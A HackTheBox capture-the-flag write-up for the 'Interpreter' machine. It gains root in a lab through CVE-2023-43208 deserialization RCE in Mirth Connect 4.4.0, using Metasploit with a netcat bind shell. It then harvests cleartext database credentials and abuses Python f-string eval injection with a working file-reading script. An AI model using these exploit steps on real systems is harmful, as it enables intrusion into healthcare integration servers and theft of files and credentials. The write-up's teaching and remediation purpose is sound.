---
tags:
  - CTF
  - HackTheBox
  - writeup
  - mirth-connect
  - CVE-2023-43208
  - java-deserialization
  - fstring-injection
  - python-eval
  - internal-service
  - database-enumeration
  - mariadb
  - flask
  - blind-exfiltration
difficulty: Medium
platform: HackTheBox
date: 2026-04-01
status: Pwned ✅
flags:
  user: aa2f9d3c7d6de6d1a02a336f1c8db58a
  root: 6c71dcdbb2d6a88e202df663afe0cce3
---

# Interpreter — HackTheBox

---

## Summary

Interpreter is a Linux machine running Mirth Connect 4.4.0, a healthcare integration engine vulnerable to pre-auth RCE via CVE-2023-43208 (Java XStream deserialization). Initial access is gained as the `mirth` service account through a bind shell (outbound traffic is blocked). The Mirth configuration file leaks MariaDB credentials, and the database reveals a channel configuration that sends transformed HL7 data to an internal Flask application (`notif.py`) running as root on port 54321. The Flask app constructs an f-string template from user-supplied XML fields and passes it through `eval()`, enabling Python f-string injection to read arbitrary files as root.

---

## Flags

| Flag | Value |
|------|-------|
| User | `aa2f9d3c7d6de6d1a02a336f1c8db58a` |
| Root | `6c71dcdbb2d6a88e202df663afe0cce3` |

---

## Enumeration

```bash
# /etc/hosts
<IP>    interpreter.htb
```

```bash
nmap -sV -sC -p- --min-rate 5000 <IP>
# 22/tcp   - SSH (OpenSSH 9.2p1)
# 80/tcp   - HTTP (Jetty) - Mirth Connect Administrator
# 443/tcp  - HTTPS (Jetty) - Mirth Connect Administrator
# 6661/tcp - Unknown (Mirth TCP Listener)
```

Mirth Connect version confirmed via API:

```bash
curl -sk https://<IP>/api/server/version -H "X-Requested-With: XMLHttpRequest"
# 4.4.0
```

> [!tip] **Mirth Connect API Requires X-Requested-With Header**
> All Mirth Connect API requests require the `X-Requested-With` header or return a 400 error. Use `XMLHttpRequest` or `OpenAPI` as the value.

Feroxbuster revealed `/webadmin/` (Struts-based admin panel) but no additional attack surface beyond the API.

---

## Step 1 — CVE-2023-43208: Pre-Auth RCE via Java Deserialization

Mirth Connect 4.4.0 is vulnerable to CVE-2023-43208, an unauthenticated RCE caused by incomplete patching of CVE-2023-37679. The vulnerability exists in the `/api/users` endpoint, which deserializes XML input using XStream without adequate class restrictions. The original patch used a denylist approach, which was bypassed using Commons Collections gadget chains.

```bash
git clone https://github.com/jakabakos/CVE-2023-43208-mirth-connect-rce-poc.git
cd CVE-2023-43208-mirth-connect-rce-poc
```

Outbound connections from the target are blocked, so reverse shells fail. A bind shell via Metasploit succeeds:

```bash
msfconsole -q
use exploit/multi/http/mirth_connect_cve_2023_43208
set RHOSTS <IP>
set RPORT 443
set SSL true
set ForceExploit true
set PAYLOAD cmd/unix/bind_netcat
set RHOST <IP>
set LPORT 9001
run
```

```bash
# In another terminal
nc <IP> 9001
# Shell as mirth user
```

> [!warning] **Outbound Firewall Rules Block Reverse Shells**
> When reverse shells fail silently, always try a bind shell as the alternative. The target listens on a port and you connect to it, bypassing egress filtering entirely.

---

## Step 2 — Mirth Configuration and Database Credential Extraction

```bash
cat /usr/local/mirthconnect/conf/mirth.properties
```

Key credentials extracted from the Mirth properties file:

| Setting | Value |
|---------|-------|
| `database.url` | `jdbc:mariadb://localhost:3306/mc_bdd_prod` |
| `database.username` | `mirthdb` |
| `database.password` | `MirthPass123!` |
| `keystore.storepass` | `5GbU5HGTOOgE` |
| `keystore.keypass` | `tAuJfQeXdnPw` |

> [!note] **Mirth Properties Files Contain Database Credentials in Cleartext**
> The `mirth.properties` file always contains database connection strings and credentials. This is standard Mirth Connect behavior and a reliable source of lateral movement credentials.

---

## Step 3 — Database Enumeration and Channel Analysis

```bash
mysql -u mirthdb -p'MirthPass123!' -D mc_bdd_prod -e "SELECT * FROM PERSON;"
# User: sedric (ID 2)

mysql -u mirthdb -p'MirthPass123!' -D mc_bdd_prod -e "SELECT * FROM PERSON_PASSWORD;"
# PBKDF2 hash - not easily crackable
```

The critical finding is the channel configuration:

```bash
mysql -u mirthdb -p'MirthPass123!' -D mc_bdd_prod -e "SELECT CHANNEL FROM CHANNEL\G"
```

The channel "INTERPRETER - HL7 TO XML TO NOTIFY" reveals the full data flow:

| Component | Detail |
|-----------|--------|
| Source | TCP Listener on port 6661 (MLLP/HL7v2) |
| Transform | HL7 fields mapped to XML patient structure |
| Destination | HTTP POST to `http://127.0.0.1:54321/addPatient` |

---

## Step 4 — Internal Service Discovery

```bash
ss -tlnp
# 127.0.0.1:54321 - Flask app (notif.py) running as root (PID 3576)
```

```bash
ps aux | grep python
# root  3576  /usr/bin/python3 /usr/local/bin/notif.py
```

```bash
ls -la /usr/local/bin/notif.py
# -rwxr----- 1 root sedric 2332 Sep 19 2025 /usr/local/bin/notif.py
```

The Flask app is only accessible from localhost, runs as root, and is readable only by root and sedric.

---

## Step 5 — Python F-String Injection (Root RCE)

Testing the `/addPatient` endpoint with valid XML reveals that single curly braces in input fields are evaluated as Python expressions:

```python
# Normal request
# firstname=John -> "Patient John Doe..."

# F-string injection
# firstname={7+7} -> "Patient 14 Doe..."
```

The vulnerable code in `notif.py`:

```python
template = f"Patient {first} {last} ({gender}), ..."
return eval(f"f'''{template}'''")
```

The input filter uses regex `^[a-zA-Z0-9._'"(){}=+/]+$`, which blocks spaces, commas, semicolons, pipes, backticks, and many special characters. Critically, it allows `{}` which enables f-string expression injection.

Exfiltrating flags by injecting `open()` calls in the `firstname` field:

```python
import urllib.request

def read_file(filepath):
    xml = ('<patient><timestamp>20250101120000</timestamp>'
           '<sender_app>WEBAPP</sender_app><id>12345</id>'
           '<firstname>{open("' + filepath + '").read()}'
           '</firstname><lastname>Doe</lastname>'
           '<birth_date>01/01/2000</birth_date>'
           '<gender>M</gender></patient>')
    req = urllib.request.Request(
        "http://127.0.0.1:54321/addPatient",
        data=xml.encode(),
        headers={"Content-Type": "application/xml"})
    r = urllib.request.urlopen(req)
    return r.read().decode()

# Read flags
print(read_file("/root/root.txt"))
# Patient 6c71dcdbb2d6a88e202df663afe0cce3 Doe...

print(read_file("/home/sedric/user.txt"))
# Patient aa2f9d3c7d6de6d1a02a336f1c8db58a Doe...
```

> [!important] **F-String Eval is Equivalent to Arbitrary Code Execution**
> When user input is placed inside a string that gets passed through `eval(f"f'''...'''")`, any Python expression inside `{}` will execute. Unlike SSTI in Jinja2, f-string injection requires no sandbox escape because `eval()` runs in the full Python interpreter context. The input regex filter is irrelevant because `open()`, `read()`, `chr()`, and other builtins contain no blocked characters.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Reverse shell (all payloads) | Outbound traffic blocked by firewall |
| SSH key injection via CVE RCE | Keys written to mirth's home but shell was `/usr/sbin/nologin`; `usermod` required root |
| Password reuse (MirthPass123! for sedric) | Authentication failure |
| Keystore passwords for sedric | Authentication failure |
| Database password update for Mirth user | Mirth PBKDF2 hash format; did not translate to system password |
| os.system() via f-string | Executed but PrivateTmp isolation prevented file exfiltration |
| pathlib/open write via f-string | Same namespace isolation prevented cross-process file access |
| SSTI (Jinja2 double braces) | App uses f-string eval, not Jinja2; `*` blocked by regex anyway |
| Algorithm confusion on birth_date | Month/day positions not eval'd; app just extracts digits |

---

## Bad Habits This Room Catches

> [!danger] **`ss -tlnp` — Internal Services Running as Root Are the Real Target**
> The Flask app on `127.0.0.1:54321` runs as root and accepts unauthenticated XML input with `eval()`. Without checking internal listeners after getting the mirth shell, you'd never find it. The Mirth shell is the *foothold*, not the *goal*. After every shell, internal service enumeration is the highest-priority step.

> [!danger] **Read Application Config Files — Not Just /etc/passwd and Cron**
> `mirth.properties` contains MariaDB credentials in cleartext. This is standard Mirth Connect behavior, not a misconfiguration. The habit: after gaining access to a service account, immediately check the application's config directory (`conf/`, `config/`, `.env`, `settings.py`, etc.) for database credentials, API keys, and internal URLs.

> [!danger] **Enumerate Database Tables Thoroughly — Channel Configs Reveal Architecture**
> The `CHANNEL` table in MariaDB contains the full Mirth channel XML, which reveals the internal Flask endpoint, its URL, HTTP method, and expected data format. Without this, discovering `/addPatient` on port 54321 would require blind fuzzing. Always dump non-obvious database tables, not just `users` and `passwords`.

---

## Don't Walk Into This

> [!warning] **Trying Reverse Shells When Outbound Traffic Is Blocked**
> Multiple reverse shell payloads execute successfully but never call back. The instinct is "my payload is wrong." But the firewall blocks outbound connections entirely. When a reverse shell fails silently (no errors, no connection), immediately try a bind shell. The target listens on a port and you connect *inward*, bypassing egress filtering.

> [!warning] **Using os.system() via F-String When PrivateTmp Is Active**
> The Flask app runs under systemd with `PrivateTmp=yes`. Files written to `/tmp` by the root Flask process are invisible to the mirth shell. The instinct is "write flag to /tmp, read it from my shell." The fix is in-band exfiltration: reflect the file contents through the HTTP response itself, so the data flows through the application's own output channel.

---

## Attack Chain Summary

```
Port 443 - Mirth Connect 4.4.0
  -> CVE-2023-43208: Pre-auth Java deserialization RCE
  -> Bind shell as mirth (outbound blocked)
  -> mirth.properties leaks MariaDB creds (mirthdb:MirthPass123!)
  -> CHANNEL table reveals internal Flask app at 127.0.0.1:54321/addPatient
  -> Port 54321 runs notif.py as root
  -> eval(f"f'''{template}'''") with user input -> f-string injection
  -> {open("/home/sedric/user.txt").read()} -> user flag
  -> {open("/root/root.txt").read()} -> root flag
```

---

## Key Concepts

**CVE-2023-43208: Mirth Connect Pre-Auth Deserialization**
This CVE is a bypass of the earlier CVE-2023-37679 patch. The original fix used an XStream class denylist to block dangerous Java classes like `ProcessBuilder`. Researchers at Horizon3.ai discovered that the denylist could be bypassed using `InvokerTransformer` from Apache Commons Collections, which was not on the denylist. The vulnerability allows unauthenticated RCE via a crafted XML POST to `/api/users`. The fix in version 4.4.1 switched from a denylist to an allowlist approach.

**Python F-String Injection via eval()**
When user-controlled strings are inserted into an f-string that is subsequently evaluated with `eval()`, any Python expression inside curly braces executes in the interpreter's full context. This is more dangerous than Jinja2 SSTI because there is no sandbox, no restricted environment, and no template engine mediation. The `open()`, `__import__()`, and other builtins are directly accessible. Input validation on individual characters (like blocking spaces and commas) is insufficient when `{}`, `()`, `"`, `.`, and `/` are allowed.

**HL7 Healthcare Data Integration**
HL7 (Health Level Seven) is the dominant messaging standard for exchanging clinical data between healthcare systems. Mirth Connect acts as an integration engine that receives HL7 messages, transforms them, and routes them to downstream systems. The MLLP (Minimum Lower Layer Protocol) wraps HL7 messages with start/end bytes (0x0B and 0x1C0D) for TCP transport. In this box, port 6661 receives HL7 via MLLP, the channel transforms it to XML, and an HTTP dispatcher sends it to the internal Flask app. Understanding this pipeline was essential to discovering the attack surface.

**Egress Filtering and Bind Shells**
When a target blocks outbound connections, reverse shells fail silently (the payload executes but never calls back). Bind shells invert the connection direction: the target listens on a port and the attacker connects inward. This bypasses egress filtering because the target never initiates an outbound connection. Always test both connection directions when a reverse shell fails.

**PrivateTmp Namespace Isolation**
systemd services configured with `PrivateTmp=yes` get their own isolated `/tmp` directory. Files written to `/tmp` by one service are invisible to other processes on the system. This affected exploitation because commands executed through the root Flask process wrote to an isolated `/tmp` that was inaccessible from the mirth shell. Exfiltrating data through the HTTP response itself bypassed this isolation entirely.

---

## Lessons Learned

1. **Version-specific service identification drives exploit selection.** The `X-Requested-With` header requirement is Mirth-specific behavior. Knowing to add this header returned the exact version (4.4.0), which immediately mapped to CVE-2023-43208. Service-specific enumeration techniques are as important as generic scanning.

2. **When outbound is blocked, pivot to bind shells or in-band exfiltration.** Multiple reverse shell attempts failed silently. Recognizing egress filtering early and switching to a bind shell saved significant time. For data exfiltration, reflecting output through the application's own HTTP response avoids filesystem isolation entirely.

3. **Application configuration files are a reliable source of lateral movement credentials.** The `mirth.properties` file contained database credentials in cleartext, which is standard Mirth behavior. Always check application config files before attempting more complex enumeration.

4. **Database channel configurations reveal internal architecture.** The Mirth channel XML exposed the complete internal data flow, including the hidden Flask endpoint, its URL path, HTTP method, and expected data format. Without this, the `/addPatient` endpoint would have required brute-force discovery.

5. **eval() with f-strings and user input is always exploitable.** Character-level regex filtering cannot prevent f-string injection when curly braces are allowed. The fix is to never use `eval()` with user-controlled template content. Use `.format_map()` with a restricted dictionary, or a proper templating engine with sandboxing.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `feroxbuster` | Directory and endpoint discovery |
| `curl` | API interaction and version fingerprinting |
| `msfconsole` | CVE-2023-43208 exploitation with bind shell payload |
| `nc` | Connecting to bind shell |
| `mysql` | MariaDB database enumeration |
| `python3` | F-string injection exploit scripts |
| `CVE-2023-43208-mirth-connect-rce-poc` | Initial RCE payload delivery |

---

*HackTheBox — Interpreter | Pwned*
